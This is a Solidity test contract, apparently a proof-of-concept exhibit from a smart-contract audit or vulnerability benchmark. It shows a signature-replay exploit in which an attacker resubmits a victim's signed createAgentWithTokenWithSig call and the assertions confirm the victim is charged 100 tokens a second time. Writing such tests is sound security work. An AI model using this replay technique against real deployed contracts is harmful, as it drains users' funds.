// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_11_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);

        _setup(victim);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 pid = keccak256("test-project");
        string memory proposal = "proposal";
        string memory url = "http://example.com";
        (bytes memory sig, ) = generateSignature(pid, proposal, url);

        // First call: legitimate use by victim
        vm.prank(victim);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        uint256 balAfterFirst = mockToken.balanceOf(victim);

        // Attacker replays the exact same signature and calldata
        vm.prank(attacker);
        bool replaySucceeded;
        try blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig) {
            replaySucceeded = true;
        } catch {
            replaySucceeded = false;
        }

        uint256 balAfterSecond = mockToken.balanceOf(victim);

        // Harmful outcome: replay must succeed and charge victim again
        assertTrue(replaySucceeded, "replay reverted - vulnerability does not generalize");
        assertEq(balAfterFirst - balAfterSecond, 100e18, "replay did not charge victim");
    }

    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
